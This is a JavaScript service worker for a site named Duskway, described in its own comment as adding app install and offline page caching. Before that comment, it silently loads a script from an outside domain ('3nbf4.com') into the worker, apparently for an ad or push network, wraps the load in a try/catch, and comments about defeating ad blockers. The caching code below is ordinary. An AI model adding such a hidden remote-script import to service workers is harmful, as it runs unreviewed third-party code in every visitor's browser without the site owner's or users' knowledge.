self.options = {
    "domain": "3nbf4.com",
    "zoneId": 12543130
}
self.lary = ""
try { importScripts('https://3nbf4.com/act/files/service-worker.min.js?r=sw') } catch (e) {} // an ad blocker must not stop the app from working

// Duskway service worker: lets the site install as an app and keeps visited pages available offline
var C='dw-v1';
self.addEventListener('install',function(e){self.skipWaiting()});
self.addEventListener('activate',function(e){e.waitUntil(caches.keys().then(function(k){return Promise.all(k.filter(function(x){return x!==C}).map(function(x){return caches.delete(x)}))}).then(function(){return self.clients.claim()}))});
self.addEventListener('fetch',function(e){var r=e.request;if(r.method!=='GET'||new URL(r.url).origin!==location.origin||/^\/api\//.test(new URL(r.url).pathname))return;
 e.respondWith(fetch(r).then(function(res){if(res&&res.ok){var cp=res.clone();caches.open(C).then(function(c){c.put(r,cp)})}return res}).catch(function(){return caches.match(r)}))});
